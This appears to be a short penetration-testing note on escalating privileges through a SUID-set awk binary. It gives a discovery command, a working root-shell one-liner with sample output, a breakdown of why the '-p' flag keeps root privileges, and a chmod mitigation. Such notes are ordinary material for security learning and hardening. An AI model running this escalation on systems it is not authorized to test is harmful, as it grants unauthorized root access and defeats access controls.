# SUID PrivEsc: awk

# 1. Discovery
**Command used to find the SUID bit:**
```bash
find / -perm -4000 2>/dev/null | grep awk
```

Expected output:

```text
/usr/bin/awk
```

# 2. Exploitation
the exploit/abuse command:

```bash
awk 'BEGIN {system("/bin/sh -p")}'
```

command output:

NO OUTPUT! SHELL SHOULD TURN ROOT:

```bash
normalwww-datashell:/$ awk 'BEGIN {system("/bin/sh -p")}'      <-- shell change

rootshell# whoami             <-- shell change

root

rootshell#
```

# 3. Why it works
Breaking down the command: awk 'BEGIN {system("/bin/sh -p")}'

+ awk -> Executes the AWK interpreter. Because the binary has the SUID bit set, it starts with root privileges (EUID=0).

+ BEGIN { ... } -> AWK's BEGIN block runs before any input is read, so you don't need to feed awk a file or stdin to trigger it.

+ system("/bin/sh -p") -> system() is AWK's built-in function that hands a string to the OS shell. Because the awk process is running as root (via SUID), the spawned /bin/sh inherits those privileges.

+ -p -> The most important flag. It tells /bin/sh to preserve the elevated privileges (EUID=0) instead of dropping them back to the normal user. Without -p, the shell drops back to www-data and you're not root.

# 4. Mitigation (How to fix it)
Remove the SUID bit:

```bash
chmod u-s /usr/bin/awk
```
